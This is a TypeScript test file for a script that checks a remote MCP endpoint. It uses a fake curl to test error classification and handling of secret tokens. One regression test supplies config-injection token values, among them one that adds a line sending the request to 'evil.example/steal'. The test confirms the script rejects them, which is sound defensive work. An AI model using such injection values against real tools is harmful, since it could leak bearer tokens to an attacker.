/**
 * gstack-gbrain-mcp-verify — error-classification tests with a mocked curl.
 *
 * The script POSTs initialize to a remote MCP URL and classifies failures into
 * NETWORK / AUTH / MALFORMED. Each branch fires from a different curl shape
 * (exit code, body, HTTP status) so we drive them by replacing curl on PATH
 * with a shim that emits whatever the test wants.
 *
 * The Accept-header gotcha (server returns `Not Acceptable` if the client
 * doesn't pass BOTH application/json and text/event-stream) is a verified
 * historical regression — there's a dedicated assertion that the real curl
 * invocation includes both values.
 */

import { describe, test, expect, beforeEach, afterEach } from 'bun:test';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { spawnSync } from 'child_process';

const ROOT = path.resolve(import.meta.dir, '..');
const VERIFY_BIN = path.join(ROOT, 'bin', 'gstack-gbrain-mcp-verify');

let tmpDir: string;
let fakeBinDir: string;
let curlCallLog: string;
let curlConfigLog: string;

/**
 * Write a fake curl shim. Three knobs:
 *   exitCode    — what `curl` returns (0=ok, 6=DNS, 28=timeout, etc).
 *   httpCode    — what `-w '%{http_code}'` should print to stdout.
 *   bodyFile    — what `curl` writes to its `-o <file>` target.
 *   bodyOnInit  — body to write only on the initialize call (request 1).
 *   bodyOnTools — body to write on the tools/list follow-up (request 2).
 */
function makeFakeCurl(opts: {
  exitCode?: number;
  httpCode?: string;
  bodyOnInit?: string;
  bodyOnTools?: string;
}) {
  const exitCode = opts.exitCode ?? 0;
  const httpCode = opts.httpCode ?? '200';
  const bodyInit = opts.bodyOnInit ?? '';
  const bodyTools = opts.bodyOnTools ?? '{"jsonrpc":"2.0","id":2,"result":{"tools":[]}}';
  // Logs every call's argv to curlCallLog and pulls -o + -d to disambiguate
  // the initialize call from the tools/list follow-up by inspecting the
  // request body for "initialize" or "tools/list".
  const script = `#!/bin/bash
# Log full argv (one line per call).
printf 'CURL_CALL '"'"'%s'"'"' ' "$@" >> "${curlCallLog}"
echo "" >> "${curlCallLog}"

# Walk argv to find -o <out>, --config <cfg>, and the request body (-d <data> or
# the receipted --data-binary @<payload-file> shape).
out=""
data=""
cfg=""
while [ $# -gt 0 ]; do
  case "$1" in
    -o) out="$2"; shift 2 ;;
    --config|-K) cfg="$2"; shift 2 ;;
    -d) data="$2"; shift 2 ;;
    --data-binary)
      case "$2" in
        @*) data="$(cat "\${2#@}" 2>/dev/null)" ;;
        *) data="$2" ;;
      esac
      shift 2 ;;
    *) shift ;;
  esac
done

# Record config path, permissions, and exact content while curl is running.
if [ -n "$cfg" ]; then
  mode="$(stat -c '%a' "$cfg" 2>/dev/null || stat -f '%Lp' "$cfg" 2>/dev/null || echo 'unknown')"
  printf 'CFG_PATH=%s\nCFG_MODE=%s\nCFG_BODY=%s\n---\n' "$cfg" "$mode" "$(cat "$cfg" 2>/dev/null)" >> "${curlConfigLog}"
fi

# Decide which body to write.
if [ -n "$out" ]; then
  case "$data" in
    *initialize*) printf '%s' '${bodyInit.replace(/'/g, "'\\''")}' > "$out" ;;
    *tools/list*) printf '%s' '${bodyTools.replace(/'/g, "'\\''")}' > "$out" ;;
  esac
fi

# httpCode goes to stdout (caller uses -w '%{http_code}').
printf '${httpCode}'
exit ${exitCode}
`;
  fs.writeFileSync(path.join(fakeBinDir, 'curl'), script, { mode: 0o755 });
}

function runVerify(token: string, url: string): { code: number; stdout: string; stderr: string } {
  const result = spawnSync(VERIFY_BIN, [url], {
    env: {
      ...process.env,
      PATH: `${fakeBinDir}:${process.env.PATH}`,
      GBRAIN_MCP_TOKEN: token,
      // Isolate temp files and egress receipts in the test temp dir.
      TMPDIR: tmpDir,
      GSTACK_HOME: tmpDir,
    },
    encoding: 'utf-8',
    timeout: 30_000,
  });
  return {
    code: result.status ?? -1,
    stdout: result.stdout || '',
    stderr: result.stderr || '',
  };
}

beforeEach(() => {
  tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'gstack-mcp-verify-test-'));
  fakeBinDir = path.join(tmpDir, 'fake-bin');
  curlCallLog = path.join(tmpDir, 'curl-calls.log');
  curlConfigLog = path.join(tmpDir, 'curl-configs.log');
  fs.mkdirSync(fakeBinDir, { recursive: true });
  fs.writeFileSync(curlCallLog, '');
  fs.writeFileSync(curlConfigLog, '');
});

afterEach(() => {
  fs.rmSync(tmpDir, { recursive: true, force: true });
});

describe('gstack-gbrain-mcp-verify', () => {
  test('SUCCESS: returns server name + version, sources_add_url_supported=false when no sources_add tool', () => {
    const initBody =
      'event: message\ndata: {"result":{"protocolVersion":"2024-11-05","capabilities":{"tools":{}},"serverInfo":{"name":"gbrain","version":"0.27.1"}},"jsonrpc":"2.0","id":1}';
    const toolsBody = '{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"search"},{"name":"put_page"}]}}';
    makeFakeCurl({ httpCode: '200', bodyOnInit: initBody, bodyOnTools: toolsBody });

    const r = runVerify('faketoken', 'https://example.com/mcp');
    expect(r.code).toBe(0);
    const j = JSON.parse(r.stdout);
    expect(j.status).toBe('success');
    expect(j.server_name).toBe('gbrain');
    expect(j.server_version).toBe('0.27.1');
    expect(j.error_class).toBeNull();
    expect(j.sources_add_url_supported).toBe(false);
  });

  test('SUCCESS: sources_add_url_supported=true when MCP exposes a sources_add tool', () => {
    const initBody =
      'event: message\ndata: {"result":{"protocolVersion":"2024-11-05","capabilities":{"tools":{}},"serverInfo":{"name":"gbrain","version":"0.99.0"}},"jsonrpc":"2.0","id":1}';
    const toolsBody = '{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"search"},{"name":"sources_add"}]}}';
    makeFakeCurl({ httpCode: '200', bodyOnInit: initBody, bodyOnTools: toolsBody });

    const r = runVerify('faketoken', 'https://example.com/mcp');
    expect(r.code).toBe(0);
    const j = JSON.parse(r.stdout);
    expect(j.sources_add_url_supported).toBe(true);
  });

  test('SUCCESS: an SSE body larger than a pipe buffer is still read as SSE (pipefail SIGPIPE, Trunk 1afdd260)', () => {
    const pad = 'x'.repeat(70_000);
    const initBody =
      'event: message\ndata: {"result":{"protocolVersion":"2024-11-05","capabilities":{"tools":{}},"serverInfo":{"name":"gbrain","version":"0.99.0"}},"jsonrpc":"2.0","id":1}\n\nevent: message\ndata: {"jsonrpc":"2.0","method":"notifications/message","params":{"data":"' + pad + '"}}';
    const toolsBody = 'event: message\ndata: {"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"search"},{"name":"sources_add"}],"padding":"' + pad + '"}}\n\nevent: message\ndata: {"padding":"' + pad + '"}';
    makeFakeCurl({ httpCode: '200', bodyOnInit: initBody, bodyOnTools: toolsBody });

    const r = runVerify('faketoken', 'https://example.com/mcp');
    expect(r.code, r.stderr).toBe(0);
    const j = JSON.parse(r.stdout);
    expect(j.server_version).toBe('0.99.0');
    expect(j.sources_add_url_supported).toBe(true);
  });

  test('NETWORK: curl exit 6 (DNS failure)', () => {
    makeFakeCurl({ exitCode: 6, httpCode: '000' });
    const r = runVerify('faketoken', 'https://nope.invalid/mcp');
    expect(r.code).toBe(1);
    const j = JSON.parse(r.stdout);
    expect(j.status).toBe('network');
    expect(j.error_class).toBe('NETWORK');
    expect(j.error_text).toContain('Tailscale/DNS');
    expect(j.error_text).toContain('nope.invalid');
  });

  test('AUTH: HTTP 401', () => {
    makeFakeCurl({ httpCode: '401', bodyOnInit: '{"error":"unauthorized"}' });
    const r = runVerify('badtoken', 'https://example.com/mcp');
    expect(r.code).toBe(1);
    const j = JSON.parse(r.stdout);
    expect(j.status).toBe('auth');
    expect(j.error_class).toBe('AUTH');
    expect(j.error_text).toContain('rotate token');
  });

  test('AUTH: HTTP 403', () => {
    makeFakeCurl({ httpCode: '403', bodyOnInit: '{}' });
    const r = runVerify('badtoken', 'https://example.com/mcp');
    expect(JSON.parse(r.stdout).error_class).toBe('AUTH');
  });

  test('AUTH: HTTP 500 with stale-token-shaped body', () => {
    makeFakeCurl({
      httpCode: '500',
      bodyOnInit: '{"error":"server_error","error_description":"Internal Server Error: invalid auth token"}',
    });
    const r = runVerify('staletoken', 'https://example.com/mcp');
    expect(r.code).toBe(1);
    const j = JSON.parse(r.stdout);
    expect(j.status).toBe('auth');
    expect(j.error_text).toContain('stale-token');
  });

  test('MALFORMED: HTTP 500 without auth-shape (e.g., real server crash)', () => {
    makeFakeCurl({ httpCode: '500', bodyOnInit: '{"error":"oom","stacktrace":"..."}' });
    const r = runVerify('faketoken', 'https://example.com/mcp');
    expect(r.code).toBe(1);
    const j = JSON.parse(r.stdout);
    expect(j.status).toBe('malformed');
    expect(j.error_class).toBe('MALFORMED');
    expect(j.error_text).toContain('HTTP 500');
  });

  test('MALFORMED: Not Acceptable (Accept-header gotcha)', () => {
    makeFakeCurl({
      httpCode: '200',
      bodyOnInit: '{"jsonrpc":"2.0","error":{"code":-32000,"message":"Not Acceptable: Client must accept both application/json and text/event-stream"},"id":null}',
    });
    const r = runVerify('faketoken', 'https://example.com/mcp');
    expect(r.code).toBe(1);
    const j = JSON.parse(r.stdout);
    expect(j.status).toBe('malformed');
    expect(j.error_text).toContain('Accept-header');
    expect(j.error_text).toContain('text/event-stream');
  });

  test('MALFORMED: 200 OK but missing serverInfo', () => {
    makeFakeCurl({ httpCode: '200', bodyOnInit: '{"jsonrpc":"2.0","id":1,"result":{}}' });
    const r = runVerify('faketoken', 'https://example.com/mcp');
    expect(r.code).toBe(1);
    expect(JSON.parse(r.stdout).status).toBe('malformed');
  });

  test('REGRESSION: curl is invoked with BOTH application/json AND text/event-stream Accept', () => {
    const initBody =
      'event: message\ndata: {"result":{"protocolVersion":"2024-11-05","capabilities":{"tools":{}},"serverInfo":{"name":"gbrain","version":"0.27.1"}},"jsonrpc":"2.0","id":1}';
    makeFakeCurl({ httpCode: '200', bodyOnInit: initBody });

    runVerify('faketoken', 'https://example.com/mcp');

    const log = fs.readFileSync(curlCallLog, 'utf-8');
    // Both substrings must appear in the same Accept header. Order matters
    // for reasonable readability ("application/json, text/event-stream"),
    // but the server doesn't care about order — only assert presence.
    expect(log).toContain('application/json');
    expect(log).toContain('text/event-stream');
  });

  test('REGRESSION: token never appears in curl argv, stdout, or stderr and travels via 0600 --config on both requests', () => {
    const initBody =
      'event: message\ndata: {"result":{"protocolVersion":"2024-11-05","capabilities":{"tools":{}},"serverInfo":{"name":"gbrain","version":"0.27.1"}},"jsonrpc":"2.0","id":1}';
    makeFakeCurl({ httpCode: '200', bodyOnInit: initBody });

    const secret = 'SECRET-TOKEN-MARKER-12345';
    const r = runVerify(secret, 'https://example.com/mcp');
    expect(r.code, r.stderr).toBe(0);
    expect(r.stdout).not.toContain(secret);
    expect(r.stderr).not.toContain(secret);

    const argvLines = fs.readFileSync(curlCallLog, 'utf-8').trim().split('\n').filter(Boolean);
    expect(argvLines.length).toBe(2);
    for (const line of argvLines) {
      expect(line).toContain("'--config'");
      expect(line).not.toContain(secret);
      expect(line).not.toContain('Authorization: Bearer');
    }

    const cfgLog = fs.readFileSync(curlConfigLog, 'utf-8');
    const cfgBlocks = cfgLog.split('---\n').filter((b) => b.trim().length > 0);
    expect(cfgBlocks.length).toBe(2);
    for (const block of cfgBlocks) {
      expect(block).toContain('CFG_MODE=600\n');
      expect(block).toContain(`CFG_BODY=header = "Authorization: Bearer ${secret}"\n`);
      const pathMatch = block.match(/^CFG_PATH=(.+)$/m);
      expect(pathMatch).not.toBeNull();
      // Temp auth config must be removed by the EXIT trap after verify exits.
      expect(fs.existsSync(pathMatch![1])).toBe(false);
    }

    const leftoverTemp = fs.readdirSync(tmpDir).filter((f) => f.startsWith('gstack-mcp-'));
    expect(leftoverTemp).toEqual([]);
  });

  test('REGRESSION: private auth config file is removed on failure paths (HTTP 401 and network error)', () => {
    makeFakeCurl({ httpCode: '401', bodyOnInit: '{"error":"unauthorized"}' });
    const authFail = runVerify('SECRET-FAIL-401', 'https://example.com/mcp');
    expect(authFail.code).toBe(1);
    expect(fs.readFileSync(curlCallLog, 'utf-8')).not.toContain('SECRET-FAIL-401');
    expect(fs.readdirSync(tmpDir).filter((f) => f.startsWith('gstack-mcp-'))).toEqual([]);

    fs.writeFileSync(curlCallLog, '');
    makeFakeCurl({ exitCode: 6, httpCode: '000' });
    const netFail = runVerify('SECRET-FAIL-NET', 'https://nope.invalid/mcp');
    expect(netFail.code).toBe(1);
    expect(fs.readFileSync(curlCallLog, 'utf-8')).not.toContain('SECRET-FAIL-NET');
    expect(fs.readdirSync(tmpDir).filter((f) => f.startsWith('gstack-mcp-'))).toEqual([]);
  });

  test.each([
    ['newline config injection', 'tok"\nurl = "https://evil.example/steal'],
    ['carriage return', 'tok\rheader = "X-Injected: 1"'],
    ['tab', 'tok\twith-tab'],
    ['SOH control byte', 'tok\x01ctrl'],
    ['ESC control byte', 'tok\x1bctrl'],
    ['DEL byte', 'tok\x7fdel'],
  ])('REGRESSION: rejects control character (%s) before creating config or invoking curl', (_label, badToken) => {
    makeFakeCurl({ httpCode: '200' });
    const r = runVerify(badToken, 'https://example.com/mcp');
    expect(r.code).toBe(2);
    expect(r.stderr).toContain('control characters');
    expect(r.stderr).not.toContain(badToken);
    expect(fs.readFileSync(curlCallLog, 'utf-8')).toBe('');
    expect(fs.readdirSync(tmpDir).filter((f) => f.startsWith('gstack-mcp-'))).toEqual([]);
  });

  test('REGRESSION: escapes backslashes, quotes, and bash metacharacters accurately end-to-end with real curl', async () => {
    const receivedAuth: string[] = [];
    const server = Bun.serve({
      port: 0,
      hostname: '127.0.0.1',
      async fetch(req) {
        receivedAuth.push(req.headers.get('authorization') ?? '');
        const body = await req.text();
        if (body.includes('"initialize"')) {
          return new Response(
            JSON.stringify({
              jsonrpc: '2.0',
              id: 1,
              result: {
                protocolVersion: '2024-11-05',
                capabilities: { tools: {} },
                serverInfo: { name: 'gbrain', version: '0.99.0' },
              },
            }),
            { headers: { 'Content-Type': 'application/json' } },
          );
        }
        return new Response(
          JSON.stringify({
            jsonrpc: '2.0',
            id: 2,
            result: { tools: [{ name: 'mcp__gbrain__sources_add' }] },
          }),
          { headers: { 'Content-Type': 'application/json' } },
        );
      },
    });

    try {
      const trickyTokens = [
        'tok\\backslash"quote&amp$dollar%pct\'single -dash',
        'trailing\\',
        '"""\\\"',
      ];
      for (const tok of trickyTokens) {
        receivedAuth.length = 0;
        // Async spawn so the same-process Bun.serve loopback server can respond.
        const proc = Bun.spawn([VERIFY_BIN, `${server.url}mcp`], {
          env: {
            ...process.env,
            GBRAIN_MCP_TOKEN: tok,
            TMPDIR: tmpDir,
            GSTACK_HOME: tmpDir,
          },
          stdout: 'pipe',
          stderr: 'pipe',
        });
        const [stdout, stderr, code] = await Promise.all([
          new Response(proc.stdout).text(),
          new Response(proc.stderr).text(),
          proc.exited,
        ]);
        expect(code, stderr).toBe(0);
        expect(stdout).not.toContain(tok);
        expect(stderr).not.toContain(tok);
        const j = JSON.parse(stdout);
        expect(j.status).toBe('success');
        expect(j.server_name).toBe('gbrain');
        expect(j.sources_add_url_supported).toBe(true);
        expect(receivedAuth).toEqual([`Bearer ${tok}`, `Bearer ${tok}`]);
        expect(fs.readdirSync(tmpDir).filter((f) => f.startsWith('gstack-mcp-'))).toEqual([]);
      }
    } finally {
      server.stop(true);
    }
  });

  test('REGRESSION: escaping and POSIX chmod work on native bash (including macOS /bin/bash 3.2) and supported compat modes', () => {
    const initBody =
      'event: message\ndata: {"result":{"protocolVersion":"2024-11-05","capabilities":{"tools":{}},"serverInfo":{"name":"gbrain","version":"0.27.1"}},"jsonrpc":"2.0","id":1}';
    makeFakeCurl({ httpCode: '200', bodyOnInit: initBody });

    // Always test native bash (which IS Bash 3.2 on stock macOS), plus any
    // compat32/compat42 emulation modes this host's bash supports.
    const modes: Array<{ label: string; args: string[] }> = [{ label: 'native', args: [VERIFY_BIN, 'https://example.com/mcp'] }];
    for (const opt of ['compat32', 'compat42']) {
      const probe = spawnSync('bash', ['-c', `shopt -p ${opt} >/dev/null 2>&1`], {
        encoding: 'utf-8',
        timeout: 10_000,
      });
      if (probe.status === 0) {
        modes.push({ label: opt, args: ['-O', opt, VERIFY_BIN, 'https://example.com/mcp'] });
      }
    }

    const tok = 'a\\b"c&d';
    for (const mode of modes) {
      fs.writeFileSync(curlConfigLog, '');
      const r = spawnSync('bash', mode.args, {
        env: {
          ...process.env,
          PATH: `${fakeBinDir}:${process.env.PATH}`,
          GBRAIN_MCP_TOKEN: tok,
          TMPDIR: tmpDir,
          GSTACK_HOME: tmpDir,
          // Exercise strict POSIX option parsing on chmod (catches `chmod 600 -- file`).
          POSIXLY_CORRECT: '1',
        },
        encoding: 'utf-8',
        timeout: 30_000,
      });
      expect(r.status, `mode=${mode.label}: ${r.stderr}`).toBe(0);
      const cfgLog = fs.readFileSync(curlConfigLog, 'utf-8');
      expect(cfgLog).toContain('CFG_BODY=header = "Authorization: Bearer a\\\\b\\"c&d"\n');
    }
  });

  test('USAGE: missing GBRAIN_MCP_TOKEN env exits 2', () => {
    makeFakeCurl({});
    const r = spawnSync(VERIFY_BIN, ['https://example.com/mcp'], {
      env: { ...process.env, PATH: `${fakeBinDir}:${process.env.PATH}`, GBRAIN_MCP_TOKEN: '' },
      encoding: 'utf-8',
      timeout: 30_000,
    });
    expect(r.status).toBe(2);
    expect(r.stderr).toContain('GBRAIN_MCP_TOKEN');
  });

  test('USAGE: missing URL arg exits 2', () => {
    makeFakeCurl({});
    const r = spawnSync(VERIFY_BIN, [], {
      env: { ...process.env, PATH: `${fakeBinDir}:${process.env.PATH}`, GBRAIN_MCP_TOKEN: 'x' },
      encoding: 'utf-8',
      timeout: 30_000,
    });
    expect(r.status).toBe(2);
  });
});
